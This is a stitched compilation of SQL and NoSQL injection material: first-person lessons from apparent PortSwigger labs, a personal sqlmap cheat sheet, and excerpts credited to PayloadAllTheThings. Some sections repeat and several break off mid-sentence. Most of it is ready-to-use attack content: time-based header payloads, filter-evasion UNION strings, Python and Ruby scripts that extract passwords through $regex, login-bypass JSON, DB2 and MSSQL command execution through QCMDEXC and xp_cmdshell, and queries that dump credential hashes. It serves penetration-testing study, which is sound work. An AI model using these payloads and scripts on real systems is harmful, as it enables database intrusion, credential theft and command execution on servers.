… two engines ("MySQL and Microsoft"), so the same instance likely required solving an equivalent injection against an MSSQL-backed route as well. Retrying the /filter payload alone was not sufficient. TRANSFERABLE LESSON: when a lab title enumerates two technologies, the deliverable is probably two proofs, one per technology, on two different endpoints. Read the title as a task list. Retrieving the right string on the wrong endpoint is a partial solve, and partial solves do not register. DEAD END: re-issuing the same @@version payload repeatedly would never have flipped the flag — the missing half was on a route never touched. Check what else the title implies before re-trying what already works. TIER: hypothesis. Lab-only.

---

## On oracle use user tables not all tables all tables returns

METHOD: Prefer the schema-scoped catalog view. On Oracle, all_tables is viewable by any user and therefore returns every table the instance owner has, which on a lab instance is dominated by Oracle's own dictionary objects. OBSERVED: SELECT table_name FROM all_tables -> 75 rows, mostly DR$*, KU$*, HS$_*, and other internal dictionary objects SELECT table_name FROM user_tables -> 2 rows, the real application tables The two real tables were not even visible in the 75-row listing without filtering, so this is not just noise — it is a listing that hides its own answer. CROSS-ENGINE PARALLEL, same lab series, different engine: SELECT table_name FROM information_schema.tables -> ~179 rows of pg_catalog and information_schema noise on PostgreSQL ... WHERE table_schema='public' -> the 2 real tables So the rule generalises to one sentence: scope the catalog query to the current schema. Oracle spells it user_tables, PostgreSQL needs table_schema='public'. MSSQL would be sys.tables scoped to the current DB.

---

## On oracle use user tables not all tables all tables returns

… le generalises to one sentence: scope the catalog query to the current schema. Oracle spells it user_tables, PostgreSQL needs table_schema='public'. MSSQL would be sys.tables scoped to the current DB. SECOND POINT, identifier case. Oracle folds unquoted identifiers to UPPERCASE. Querying WHERE table_name='users_alvvnz' in lowercase returns zero rows and looks like "the table does not exist", when the stored value is USERS_ALVVNZ. Always copy the identifier exactly as the catalog returned it. This is a distinct trap from the arity/counting traps: here the row count is genuinely zero rather than the request erroring. ENGINE DISCRIMINATOR worth reusing: sys.objects 500s on both PostgreSQL and Oracle, because sys.* is SQL Server's catalog. A 500 on sys.objects is itself evidence the engine is NOT SQL Server, which is cheaper than enumerating vendor functions. TIER: hypothesis. Lab-derived, but the schema-scoping rule is standard practice.

---

## Oracle listagg within group order by col sorts alphabeticall

METHOD: When concatenating an entire system view in Oracle and the output order matters, expose the row number in a subquery and order by THAT. Ordering by the value column silently alphabetises. OBSERVED: v$version has 5 banner rows. Lab required the exact concatenation in v$version row order. ' UNION SELECT banner,NULL FROM v$version-- -> 200, 5 rows, each a full banner: CORE 11.2.0.2.0 Production NLSRTL Version 11.2.0.2.0 - Production Oracle Database 11g Express Edition Release 11.2.0.2.0 - 64bit Production PL/SQL Release 11.2.0.2.0 - Production TNS for Linux: Version 11.2.0.2.0 - Production LISTAGG(banner, ', ') WITHIN GROUP (ORDER BY banner) -> 200 but WRONG ORDER, alphabetical: "CORE..., NLSRTL..., Oracle Database..., PL/SQL..., TNS..." Accepted as valid SQL but does not match the required string. Lab stayed unsolved on this. LISTAGG(banner, ', ') WITHIN GROUP (ORDER BY rn) FROM (SELECT banner, ROWNUM rn FROM v$version) -> 200, EXACT required string, solved. TRANSFERABLE LESSON: ORDER BY on the concatenated column is a value sort. Any time native/insertion order is required (version banners, multi-row config dumps, ordered log fragments) wrap in SELECT ..., ROWNUM rn and …

---

## Oracle listagg within group order by col sorts alphabeticall

… on the concatenated column is a value sort. Any time native/insertion order is required (version banners, multi-row config dumps, ordered log fragments) wrap in SELECT ..., ROWNUM rn and order by rn. DEAD END: ' UNION SELECT (SELECT banner FROM v$version WHERE rownum=1)||', '||... five scalar subqueries ...,NULL FROM dual-- returned 200 but rendered "Oracle Database..., , , ," — rownum=N inside a correlated scalar subquery did NOT pick the Nth row reliably; positions 2-5 came back empty. Scalar-subquery rownum is not equivalent to ordering the outer set. The inline-view ROWNUM approach is the one that works. TIER: hypothesis. Lab-only.

---

## Oracle missing from dual and union column arity mismatch bot

METHOD: On Oracle, do not infer the cause of a UNION 500 from the status code alone. Confirm arity with a well-formed probe that INCLUDES FROM dual. OBSERVED: target had 2 columns, both rendered. ' ORDER BY 1-- -> 200, 4 rows ' ORDER BY 2-- -> 200, 4 rows ' ORDER BY 3-- -> 500 ' ORDER BY 4/5/6-> 500 Two DIFFERENT failures, identical 500: ' UNION SELECT NULL FROM dual-- -> 500 (arity mismatch: 1 vs 2) ' UNION SELECT NULL-- -> 500 (Oracle requires FROM on every SELECT) So a 500 could mean wrong column count OR missing FROM. Indistinguishable from status alone. RESOLUTION: always attach FROM dual before drawing any conclusion from a 500. ' UNION SELECT NULL,NULL FROM dual-- -> 200, clean ' UNION SELECT 'AAA','BBB' FROM dual-- -> 200, AAA in rowheader, BBB in cell This distinguishes the two cases: 200 with FROM dual means arity is right; 500 with FROM dual still present means arity is wrong. TRANSFERABLE LESSON: the hint "Oracle needs FROM dual" is easy to apply too early. Applying FROM dual first collapses an ambiguous 500 into a readable signal. Prefer probes that are well-formed in every dimension except the one you are testing.

---

## Oracle missing from dual and union column arity mismatch bot

FROM dual" is easy to apply too early. Applying FROM dual first collapses an ambiguous 500 into a readable signal. Prefer probes that are well-formed in every dimension except the one you are testing. DEAD ENDS: the inline-view form ' UNION SELECT banner||' <<ROWn>> '||version,NULL FROM (SELECT banner,version FROM v$version ORDER BY rownum=n)-- returned 500 AND flipped the lab to Solved. See the separate note on the solve banner appearing alongside an error. TIER: hypothesis. Lab-only.

---

## Portswigger s own solution writes trackingid xyz as a placeh

METHOD: A published solution that uses a placeholder identifier is describing the SHAPE of the payload, not its content. Substitute the real value from the live target or the oracle silently reports false forever. OBSERVED. The official solution for this lab reads "let's say the original value of the cookie is TrackingId=xyz" and every payload it then gives begins xyz' AND .... Taken literally: xyz' AND '1'='1 -> no match (condition is true, yet no row) The reason is that the injected value is being filtered, not just concatenated. The query is effectively looking for rows where the tracking id equals the literal string xyz, and no such row exists, so the page renders its "no results" branch no matter what the rest of the condition evaluates to. Every probe reads false, including probes that are known to be true. By contrast, the real cookie value from the browser jar (a base64-ish token) gave the expected true/false split: <real-tid>' AND '1'='1 -> Welcome back message present <real-tid>' AND '1'='2 -> absent Or form is immune to this because it does not depend on the identifier matching: xyz' OR '1'='1 -> present

---

## Portswigger s own solution writes trackingid xyz as a placeh

AND '1'='1 -> Welcome back message present <real-tid>' AND '1'='2 -> absent Or form is immune to this because it does not depend on the identifier matching: xyz' OR '1'='1 -> present DEAD END this caused: I spent a long stretch concluding the oracle was broken or the app was non-deterministic, because with xyz EVERY value was false. The true signal was that I was querying for a tracking id that does not exist. Control probes are what exposed it. TRANSFERABLE: whenever a writeup uses a placeholder like xyz, foo, example.com or <value>, read it as a diagram. Confirm the anchor value exists before trusting any boolean result built on top of it. And prefer an OR-based anchor when the surrounding query filters on your injected identifier. TIER: hypothesis. The failure mode is general; the specific query is a lab's.

---

## Rendered union output can use the columnheader aria role so

METHOD: When checking whether injected data rendered, do not assume a fixed ARIA role. Read the snapshot structure first. A dump that returns zero rowheader matches may still contain the data under a different role. OBSERVED, same app family, different roles per lab: retrieving data from other tables -> - rowheader "carlos" / - cell "aval5zjrnxbs1u12jg5x" multiple values in single column -> - columnheader "wiener~5qolds0oglylgis12md9" Both were successful dumps. WHAT BIT ME: grepping for rowheader on the single-column lab returned 0 rows and read as "the injection failed, no data extracted". The three credentials were present in the page the whole time, rendered as columnheader. Verified by reading the raw snapshot, which showed: - table: - rowgroup: - row: - columnheader "wiener~5qolds0oglylgis12md9" TRANSFERABLE: the role is chosen by the lab's markup, not by the injection. When auditing a dump, check for the literal injected values or any *_header/*cell role before concluding nothing rendered. TIER: hypothesis. Lab-only, but the false-negative-in-your-own-verification lesson is general.

---

## Send a known true and known false control with every blind s

METHOD: A boolean blind oracle gives you one bit per request and no error channel. A payload that is syntactically broken and a condition that is genuinely false produce IDENTICAL output. Bracket every batch with probes whose answers you already know, so the batch diagnoses itself. OBSERVED. In this lab one batch of 36 character-equality probes came back false across the board. Two probes in the same batch were length conditions: length > 19 -> TRUE length = 20 -> TRUE all 36 per-character equality tests -> FALSE The length probes proved the oracle was live and the table readable. So the all-false character results could only be a fault in how the character payload was built, not a property of the target. That single observation redirected hours of work away from "the password contains no characters I guessed" and onto quote balancing, which was in fact the bug (see the unclosed-quote note in this class). RULE I now apply: - one known-TRUE probe at the start of the batch - one known-FALSE probe at the end of the batch - if the true probe reads false, the batch is broken: fix the payload, do not interpret the results - only if both controls read correctly are the interior results …

---

## Send a known true and known false control with every blind s

… the end of the batch - if the true probe reads false, the batch is broken: fix the payload, do not interpret the results - only if both controls read correctly are the interior results meaningful Without controls, a broken payload and a negative result are indistinguishable, and the natural but wrong conclusion is that the guessed value is wrong. That misdirection is the expensive failure, not the wasted requests. TRANSFERABLE: applies to any boolean blind channel — cookie, header, user-agent, or out-of-band request that arrives or does not. The same bracketing logic validates time-based channels by checking a known-short and known-long sleep. TIER: hypothesis.

---

## Union column arity mistake can return http 200 with zero row

METHOD: Pin the column count with a canary pair before trusting ANY zero-row result. A 200 with nothing rendered is not evidence that your predicate matched nothing. OBSERVED on PostgreSQL, target query had 2 columns, both rendered: ' UNION SELECT 'X','Y'-- -> 200, X in rowheader, Y in cell. Arity 2, both visible. ' UNION SELECT column_name||':'||column_name,NULL FROM information_schema.columns-- -> 200, ZERO rows <-- the trap ' UNION SELECT tablename FROM pg_tables-- -> 500 ' UNION SELECT table_schema||'.'||table_name, table_type FROM information_schema.tables-- -> 200, 179 rows (real results) The two failures above were both my own arity mistakes (I dropped the second UNION column). What made them misleading: - The 500 at least signals a failed query. - The 200-with-zero-rows is the dangerous one. It reads identically to "that table has no such column" or "the filter matched nothing". I had wrongly concluded information_schema.columns was unusable on this target. RESOLUTION: before interpreting an empty result, re-issue with a literal filler to force arity, e.g. SELECT <expr>, 'x'. If the filler renders, arity was right and the empty result is real. Only then is it about your …

---

## Union column arity mistake can return http 200 with zero row

… ting an empty result, re-issue with a literal filler to force arity, e.g. SELECT <expr>, 'x'. If the filler renders, arity was right and the empty result is real. Only then is it about your predicate. TRANSFERABLE LESSON: an empty result from injection is a claim about the DATABASE, not about your query. Prove the query works before believing the answer it gives you. TIER: hypothesis. Lab-only, but the zero-vs-error confusion is engine-independent.

---

## Union select into a numeric column 500s concatenate multiple

METHOD: When a UNION query's target columns are numeric, you cannot place a string in either one. Concatenate the values you need into the single string-compatible column and NULL the rest. OBSERVED on a 2-column product query where column 1 is numeric (price) and column 2 is the name: ' UNION SELECT 1,2-- -> 500 ' UNION SELECT 'aa',2-- -> 500 col 1 rejects a string ' UNION SELECT 'aa','bb'-- -> 500 ' UNION SELECT 1,'bb'-- -> 200, rowheader "bb" col 2 accepts strings Fixed by concatenating into column 2: ' UNION SELECT NULL, username||'~'||password FROM users-- -> columnheader "wiener~5qolds0oglylgis12md9" -> columnheader "administrator~kuf6wfjxd1ctx9iopaep" -> columnheader "carlos~jza2hqksa0il0b6bcjho" A delimiter matters. Concatenating with no separator produces ambiguous strings when values have varying length; an explicit '~' or ' :: ' makes each row parseable by eye. DEAD END: ORDER BY 1 to hoist the target account to the top was a NO-OP here, because column 1 was NULL on every row so the sort key was constant. It silently returned the identical row order as no ORDER BY at all. ORDER BY 2 works in this shape. Same payload text, opposite behaviour from the sibling lab where …

---

## Union select into a numeric column 500s concatenate multiple

… at all. ORDER BY 2 works in this shape. Same payload text, opposite behaviour from the sibling lab where column 1 carried username — verify which column actually holds data before trusting a sort key. TRANSFERABLE: NULL filler plus concatenation is the general answer to "I have N values but only one string column". TIER: hypothesis. Lab-only.

---

## Sqli

… sudo apt install mysql-server sudo systemctl start mysql sudo mysql_secure_installation mysql -u root -p show databases; use mysql; show tables; select * from user; #selecting all from user table select * from user where USER="root"; #selecting all from the user root only system clear; create database hossam; use hossam; show tables; #nothing added yet :D create table employees(name VARCHAR(200), age VARCHAR(20), salary VARCHAR(10)); show tables; describe employees; # overview ov the table insert into employees values("hossam", "23"); #error, as it doesn't match the number of columns insert into employees(name, age) values("hossam", "23"); select * from employees; insert into employees(name, age) values("john", "44"); insert into employees(name, age) values("ali", "80"); select * from employees; select * from employees where name="john"; select * from employees where age="80"; select name from employees; # show a specific column drop table employees; # delete a table show databases; use hossam; create table user(username varchar(255), password varchar(255)); show tables; rename table user to users; select * from users; select * from users where username="Ali"; select * from …

---

## Sqli

… sword varchar(255)); show tables; rename table user to users; select * from users; select * from users where username="Ali"; select * from users where username="" or 1=1; "or 1=1;# or try 'or 1=1;# google dorks site:example.com inurl:.php | inurl:.asp | inurl:.aspx | inurl:.jsp | inurl:.cgi | inurl:.pl | inurl:.py | inurl:.sql | inurl:.htm | inurl:.html | inurl:.cfm

---

## sqlmap -r request.txt --risk 3 --level 5 --tamper=space2comment --random-agent

… payloads: ' OR 1=1-- 1 or 1=1-- a' or 1=1-- admin'-- 1%27/*!50000UNION*/SELECT*/1,@@version,user()--+ in login page: admin = administrator pass = $pass select * from users where username="administrator" and password"$pass"; payload: password" or 1=1; sqlmap -u "https://example.com/file.php" --data {"id":"*"} sqlmap -u "https://example.com/file.ashx?id=*&name=oajof&age=xxx" -p id --technique=BEUSTQ --dbs nano request.txt:- from burp. This way, sqlmap checks everything, cookie, params, host, header and all. POST /file.php HTTP/1.1 Host: example.com Content-Length: 10 Content-Type: application/json { "id":"1" } then:- sqlmap -r request.txt --batch --random-agent --tamper=space2comment,randomcase --drop-set-cookie --banner --threads 10 --dbs sqlmap -u "https://google.com?offset=1" -p offset --level 5 --risk 3 --dbms=MySQL --hostname --ignore-code 500 --ignore-code 500 orany other code to avoid errors while injecting check cookies , user-agent- x-forwarde-for , host sqlmap -u https://hossamshady11.github.io --headers="Cookie: *" -H "x-forwarded-for: *" -H "x-forwarded-Host: *" --cookie="id=*" --dump-all

---

## sqlmap -r request.txt --risk 3 --level 5 --tamper=space2comment --random-agent

… njecting check cookies , user-agent- x-forwarde-for , host sqlmap -u https://hossamshady11.github.io --headers="Cookie: *" -H "x-forwarded-for: *" -H "x-forwarded-Host: *" --cookie="id=*" --dump-all we can use the shole request in a file with - r or check each header seprately we can use --headers or - H first test we add ' or "" just to check for errors. and even if no error we proceed normally with other checks. if website uses php technology focus on SQLi we test in url params, search boxes, request headers thats why in headers we take them into a file and use -r request.txt --tamper=apostrophmask #bypass ; ban sqlmap techniques : B: Boolean-based blind E: Error-based U: Union query-based S: Stacked queries T: Time-based blind ' or sleep(10);-- - Q: Inline queries to use all => --technique=BEUSTQ For login pages usually the request is something like this: SELECT * from users where username='administrator' AND password='x' so we can try in the username: administrator'-- and put anything in password SQL Injection Core Idea: Does the page look like it might need to call on stored data? There exist some SQLi polyglots, i.e (Mathias Karlsson); SLEEP(1) /*‘ or SLEEP(1) or ‘“ or …

---

## sqlmap -r request.txt --risk 3 --level 5 --tamper=space2comment --random-agent

… hich contain text, using a payload like the following in the category parameter: 'union select 'abc','def'# 3. Use the following payload to display the database version: 'union select @@version, null# Lab: SQL injection attack, listing the database contents on non-Oracle databases --SQLMAP 1. Use the following payload to retrieve the list of tables in the database: '+UNION+SELECT+table_name,+NULL+FROM+information_schema.tables-- 2. Find the name of the table containing user credentials. 3. Use the following payload (replacing the table name) to retrieve the details of the columns in the table: '+UNION+SELECT+column_name,+NULL+FROM+information_schema.columns+where+table_name='users_erfnwo'-- 4. Find the names of the columns containing usernames and passwords. 5. Use the following payload (replacing the table and column names) to retrieve the usernames and passwords for all users: '+UNION+SELECT+username_wzcmbc,password_dczkax+FROM+users_erfnwo-- Lab: SQL injection attack, listing the database contents on Oracle --SQLMAP Lab: SQL injection UNION attack, determining number of columns returned by the query --SQLMAP ' UNION SELECT NULL, NULL, NULL-- Lab: SQL injection UNION attack, …

---

## Sqli

Accept: "'or sleep(30)='" Accept-Charset: "'or sleep(30)='" Accept-Datetime: "'or sleep(30)='" Accept-Encoding: "'or sleep(30)='" Accept-Language: "'or sleep(30)='" Authorization: "'or sleep(30)='" Cache-Control: "'or sleep(30)='" Connection: "'or sleep(30)='" Content-Length: "'or sleep(30)='" Content-MD5: "'or sleep(30)='" Content-Type: "'or sleep(30)='" Cookie: "'or sleep(30)='" Date: "'or sleep(30)='" Expect: "'or sleep(30)='" Forwarded: "'or sleep(30)='" From: "'or sleep(30)='" If-Match: "'or sleep(30)='" X-Forwarded-For: 0'XOR(if(now()=sysdate(),sleep(1),0))XOR'Z

---

## Sqli

" or sleep(5)=" ' or sleep(5)=' 1) or sleep(5)# ") or sleep(5)=" ') or sleep(5)=' 1)) or sleep(5)# ")) or sleep(5)=" ')) or sleep(5)=' ;waitfor delay '0:0:5'-- );waitfor delay '0:0:5'-- "' OR 1=1 -- '"@example.com

---

## Sqli

" ' or sleep(5)=' 1) or sleep(5)# ") or sleep(5)=" ') or sleep(5)=' 1)) or sleep(5)# ")) or sleep(5)=" ')) or sleep(5)=' ;waitfor delay '0:0:5'-- );waitfor delay '0:0:5'-- "' OR 1=1 -- '"@example.com `SELECT * FROM * WHERE OWNER = 'NAME_OF_DB'` `sELeCt * fRoM * wHerE OWNER = 'NAME_OF_DB'` `http://example.com/index.php?page_id=-1 UnIoN SeLeCT 1,2,3,4` `UniOn(SeLeCt 1,2,3,4,5,6,7,8,9,10)` `UniOn%28SeLeCt+1%2C2%2C3%2C4%2C5%2C6%2C7%2C8%2C9%2C10%29` `https://example.com/page.php?id=1%252f%252a*/UNION%252f%252a /SELECT` `/?id=1+union+select+1,2--` `/?id=1+un/**/ion+sel/**/ect+1,2--` `index.php?page_id=-1 %55nION/**/%53ElecT 1,2,3,4` `'union%a0select pass from users#` `index.php?page_id=-1 /*!UNION*/ /*!SELECT*/ 1,2,3` `http://test.com/test?id=1%09union%23%0A%0Dselect%2D%2D%0A%0D1,2,3` `?id=‘-sqlite_version() UNION SELECT passwords FROM users --` ' UniOn SelEcT 1,2,3-- - ' UNI/**/ON SEL/**/ECT 1,2,3-- - 0-3661)%20OR%20MAKE_SET(8165=8165,7677)%20AND%20(4334=4334 ' UNION (SELECT 1,2,3)-- - ' AND SUBSTRING((SELECT TOP 1 password FROM users),1,1)='a'-- - ' AND (SELECT SUBSTR((SELECT password FROM users WHERE rownum=1),1,1) FROM DUAL)='a'-- - ' AND (SELECT * FROM (SELECT(SLEEP(5)))a)-- - '; …

---

## sqlmap -u https://example.com/file.php" --cookie="id=*"		# we know the param is in the cookie

… sqlmap.py --level=5 --risk=3 --tamper=space2comment --random-agent -u https://█████████ --data="████████&██████" -p username --dbms=mysql another way is to copy an intercepted post request from burp into a txt file and use sqlmap

---

## NoSQL Injection

> NoSQL databases provide looser consistency restrictions than traditional SQL databases. By requiring fewer relational constraints and consistency checks, NoSQL databases often offer performance and scaling benefits. Yet these databases are still potentially vulnerable to injection attacks, even if they aren't using the traditional SQL syntax.

> Source: PayloadAllTheThings

---

## GET

Python script:

```python
import requests import urllib3 import string import urllib urllib3.disable_warnings() username='admin' password='' u='http://example.org/login' while True: for c in string.printable: if c not in ['*','+','.','?','|', '#', '&', '$']: payload=f"?username={username}&password[$regex]=^{password + c}" r = requests.get(u + payload) if 'Yeah' in r.text: print(f"Found one more char : {password+c}") password += c
```

Ruby script:

```ruby
require 'httpx' username = 'admin' password = '' url = 'http://example.org/login' # CHARSET = (?!..?~).to_a # all ASCII printable characters CHARSET = [*'0'..'9',*'a'..'z','-'] # alphanumeric + '-' GET_EXCLUDE = ['*','+','.','?','|', '#', '&', '$'] session = HTTPX.plugin(:persistent) while true CHARSET.each do |c| unless GET_EXCLUDE.include?(c) payload = "?username=#{username}&password[$regex]=^#{password + c}" res = session.get(url + payload) if res.body.to_s.match?('Yeah') puts "Found one more char : #{password + c}" password += c end end end end
```

> Source: PayloadAllTheThings

---

## POST with JSON Body

Python script:

```python
import requests import urllib3 import string import urllib urllib3.disable_warnings() username="admin" password="" u="http://example.org/login" headers={'content-type': 'application/json'} while True: for c in string.printable: if c not in ['*','+','.','?','|']: payload='{"username": {"$eq": "%s"}, "password": {"$regex": "^%s" }}' % (username, password + c) r = requests.post(u, data = payload, headers = headers, verify = False, allow_redirects = False) if 'OK' in r.text or r.status_code == 302: print("Found one more char : %s" % (password+c)) password += c
```

> Source: PayloadAllTheThings

---

## POST with urlencoded Body

Python script:

```python
import requests import urllib3 import string import urllib urllib3.disable_warnings() username="admin" password="" u="http://example.org/login" headers={'content-type': 'application/x-www-form-urlencoded'} while True: for c in string.printable: if c not in ['*','+','.','?','|','&','$']: payload='user=%s&pass[$regex]=^%s&remember=on' % (username, password + c) r = requests.post(u, data = payload, headers = headers, verify = False, allow_redirects = False) if r.status_code == 302 and r.headers['Location'] == '/dashboard': print("Found one more char : %s" % (password+c)) password += c
```

> Source: PayloadAllTheThings

---

## NoSQL Injection — Methodology

NoSQL injection occurs when an attacker manipulates queries by injecting malicious input into a NoSQL database query. Unlike SQL injection, NoSQL injection often exploits JSON-based queries and operators like `$ne`, `$gt`, `$regex`, or `$where` in MongoDB.

> Source: PayloadAllTheThings

---

## Authentication Bypass

Basic authentication bypass using not equal (`$ne`) or greater (`$gt`) * HTTP data

```ps1
username[$ne]=toto&password[$ne]=toto login[$regex]=a.*&pass[$ne]=lol login[$gt]=admin&login[$lt]=test&pass[$ne]=1 login[$nin][]=admin&login[$nin][]=test&pass[$ne]=toto
```

* JSON data

```json
{"username": {"$ne": null}, "password": {"$ne": null}} {"username": {"$ne": "foo"}, "password": {"$ne": "bar"}} {"username": {"$gt": undefined}, "password": {"$gt": undefined}} {"username": {"$gt":""}, "password": {"$gt":""}}
```

> Source: PayloadAllTheThings

---

## Extract Data Information

Extract data with "`$regex`" query operator. * HTTP data

```ps1
username[$ne]=toto&password[$regex]=m.{2} username[$ne]=toto&password[$regex]=md.{1} username[$ne]=toto&password[$regex]=mdp username[$ne]=toto&password[$regex]=m.* username[$ne]=toto&password[$regex]=md.*
```

* JSON data

```json
{"username": {"$eq": "admin"}, "password": {"$regex": "^m" }} {"username": {"$eq": "admin"}, "password": {"$regex": "^md" }} {"username": {"$eq": "admin"}, "password": {"$regex": "^mdp" }}
```

Extract data with "`$in`" query operator.

```json
{"username":{"$in":["Admin", "4dm1n", "admin", "root", "administrator"]},"password":{"$gt":""}}
```

> Source: PayloadAllTheThings

---

## Extract Length Information

Inject a payload using the $regex operator. The injection will work when the length is correct.

```ps1
username[$ne]=toto&password[$regex]=.{1} username[$ne]=toto&password[$regex]=.{3}
```

> Source: PayloadAllTheThings

---

## Operator Injection

| Operator | Description | | -------- | ------------------ | | $ne | not equal | | $regex | regular expression | | $gt | greater than | | $lt | lower than | | $nin | not in | Example: A web application has a product search feature

```js
db.products.find({ "price": userInput })
```

An attacker can inject a NoSQL query: `{ "$gt": 0 }`.

```js
db.products.find({ "price": { "$gt": 0 } })
```

Instead of returning a specific product, the database returns all products with a price greater than zero, leaking data.

> Source: PayloadAllTheThings

---

## WAF and Filters

**Remove pre-condition**: In MongoDB, if a document contains duplicate keys, only the last occurrence of the key will take precedence.

```js
{"id":"10", "id":"100"}
```

In this case, the final value of "id" will be "100".

> Source: PayloadAllTheThings

---

## Google BigQuery SQL Injection

> Google BigQuery SQL Injection is a type of security vulnerability where an attacker can execute arbitrary SQL queries on a Google BigQuery database by manipulating user inputs that are incorporated into SQL queries without proper sanitization. This can lead to unauthorized data access, data manipulation, or other malicious activities.

> Source: PayloadAllTheThings

---

## BigQuery Error Based

| SQL Query | Description | | -------------------------------------------------------- | ---------------- | | `' OR if(1/(length((select('a')))-1)=1,true,false) OR '` | Division by zero | | `select CAST(@@project_id AS INT64)` | Casting |

> Source: PayloadAllTheThings

---

## BigQuery Union Based

```ps1
UNION ALL SELECT (SELECT @@project_id),1,1,1,1,1,1)) AS T1 GROUP BY column_name# true) GROUP BY column_name LIMIT 1 UNION ALL SELECT (SELECT 'asd'),1,1,1,1,1,1)) AS T1 GROUP BY column_name# true) GROUP BY column_name LIMIT 1 UNION ALL SELECT (SELECT @@project_id),1,1,1,1,1,1)) AS T1 GROUP BY column_name# ' GROUP BY column_name UNION ALL SELECT column_name,1,1 FROM (select column_name AS new_name from `project_id.dataset_name.table_name`) AS A GROUP BY column_name#
```

> Source: PayloadAllTheThings

---

## Cassandra Injection

> Apache Cassandra is a free and open-source distributed wide column store NoSQL database management system.

> Source: PayloadAllTheThings

---

## CQL Injection Limitations

* Cassandra is a non-relational database, so CQL doesn't support `JOIN` or `UNION` statements, which makes cross-table queries more challenging. * Additionally, Cassandra lacks convenient built-in functions like `DATABASE()` or `USER()` for retrieving database metadata. * Another limitation is the absence of the `OR` operator in CQL, which prevents creating always-true conditions; for instance, a query like `SELECT * FROM table WHERE col1='a' OR col2='b';` will be rejected. * Time-based SQL injections, which typically rely on functions like `SLEEP()` to introduce a delay, are also difficult to execute in CQL since it doesn’t include a `SLEEP()` function. * CQL does not allow subqueries or other nested statements, so a query like `SELECT * FROM table WHERE column=(SELECT column FROM table LIMIT 1);` would be rejected.

> Source: PayloadAllTheThings

---

## Example #2

```sql
username: admin'/* password: */and pass>'
```

The injection would look like the following SQL query

```sql
SELECT * FROM users WHERE user = 'admin'/*' AND pass = '*/and pass>'' ALLOW FILTERING;
```

> Source: PayloadAllTheThings

---

## DB2 Injection

> IBM DB2 is a family of relational database management systems (RDBMS) developed by IBM. Originally created in the 1980s for mainframes, DB2 has evolved to support various platforms and workloads, including distributed systems, cloud environments, and hybrid deployments.

> Source: PayloadAllTheThings

---

## DB2 Command Execution

> The QSYS2.QCMDEXC() procedure and scalar function can be used to execute IBM i CL commands. Using the `QSYS2.QCMDEXC()` on IBM i (previously named AS-400), it is possibile to achieve command execution.

```sql
'||QCMDEXC('QSH CMD(''system dspusrprf PROFILE'')')
```

In many cases, the command output is not returned directly. The following approach works in two steps: first, execute the command and redirect both standard output and standard error to `/tmp/qsh_output.txt` then, read the contents of that file using `QSYS2.IFS_READ_UTF8`.

```sql
QSYS2.QCMDEXC('QSH CMD(''system dspusrprf PROFILE > /tmp/qsh_output.txt 2>&1'')') SELECT LINE FROM TABLE(QSYS2.IFS_READ_UTF8('/tmp/qsh_output.txt',2147483647,'NONE'))
```

> Source: PayloadAllTheThings

---

## DB2 Error Based

```sql
-- Returns all in one xml-formatted string select xmlagg(xmlrow(table_schema)) from sysibm.tables -- Same but without repeated elements select xmlagg(xmlrow(table_schema)) from (select distinct(table_schema) from sysibm.tables) -- Returns all in one xml-formatted string. -- May need CAST(xml2clob(… AS varchar(500)) to display the result. select xml2clob(xmelement(name t, table_schema)) from sysibm.tables
```

> Source: PayloadAllTheThings

---

## DB2 Time Based

Heavy queries, if user starts with ascii 68 ('D'), the heavy query will be executed, delaying the response.

```sql
' and (SELECT count(*) from sysibm.columns t1, sysibm.columns t2, sysibm.columns t3)>0 and (select ascii(substr(user,1,1)) from sysibm.sysdummy1)=68
```

> Source: PayloadAllTheThings

---

## MSSQL Injection

> MSSQL Injection is a type of security vulnerability that can occur when an attacker can insert or "inject" malicious SQL code into a query executed by a Microsoft SQL Server (MSSQL) database. This typically happens when user inputs are directly included in SQL queries without proper sanitization or parameterization. SQL Injection can lead to serious consequences such as unauthorized data access, data manipulation, and even gaining control over the database server.

> Source: PayloadAllTheThings

---

## MSSQL Blind Based

```sql
AND LEN(SELECT TOP 1 username FROM tblusers)=5 ; -- -
```

```sql
SELECT @@version WHERE @@version LIKE '%12.0.2000.8%' WITH data AS (SELECT (ROW_NUMBER() OVER (ORDER BY message)) as row,* FROM log_table) SELECT message FROM data WHERE row = 1 and message like 't%'
```

> Source: PayloadAllTheThings

---

## MSSQL Blind With Substring Equivalent

| Function | Example | | ----------- | ---------------------------------------- | | `SUBSTRING` | `SUBSTRING('foobar', <START>, <LENGTH>)` | Examples:

```sql
AND ASCII(SUBSTRING(SELECT TOP 1 username FROM tblusers),1,1)=97 AND UNICODE(SUBSTRING((SELECT 'A'),1,1))>64-- AND SELECT SUBSTRING(table_name,1,1) FROM information_schema.tables > 'A' AND ISNULL(ASCII(SUBSTRING(CAST((SELECT LOWER(db_name(0)))AS varchar(8000)),1,1)),0)>90
```

> Source: PayloadAllTheThings

---

## Python Script

> Executed by a different user than the one using `xp_cmdshell` to execute commands

```powershell
EXECUTE sp_execute_external_script @language = N'Python', @script = N'print(__import__("getpass").getuser())' EXECUTE sp_execute_external_script @language = N'Python', @script = N'print(__import__("os").system("whoami"))' EXECUTE sp_execute_external_script @language = N'Python', @script = N'print(open("C:\\inetpub\\wwwroot\\web.config", "r").read())'
```

> Source: PayloadAllTheThings

---

## XP_CMDSHELL

`xp_cmdshell` is a system stored procedure in Microsoft SQL Server that allows you to run operating system commands directly from within T-SQL (Transact-SQL).

```sql
EXEC xp_cmdshell "net user"; EXEC master.dbo.xp_cmdshell 'cmd.exe dir c:'; EXEC master.dbo.xp_cmdshell 'ping 127.0.0.1';
```

If you need to reactivate `xp_cmdshell`, it is disabled by default in SQL Server 2005.

```sql
-- Enable advanced options EXEC sp_configure 'show advanced options',1; RECONFIGURE; -- Enable xp_cmdshell EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;
```

> Source: PayloadAllTheThings

---

## MSSQL Database Credentials

* **MSSQL 2000**: Hashcat mode 131: `0x01002702560500000000000000000000000000000000000000008db43dd9b1972a636ad0c7d4b8c515cb8ce46578`

```sql
SELECT name, password FROM master..sysxlogins SELECT name, master.dbo.fn_varbintohexstr(password) FROM master..sysxlogins -- Need to convert to hex to return hashes in MSSQL error message / some version of query analyzer
```

* **MSSQL 2005**: Hashcat mode 132: `0x010018102152f8f28c8499d8ef263c53f8be369d799f931b2fbe`

```sql
SELECT name, password_hash FROM master.sys.sql_logins SELECT name + '-' + master.sys.fn_varbintohexstr(password_hash) from master.sys.sql_logins
```

> Source: PayloadAllTheThings

---

## MSSQL List Columns

```sql
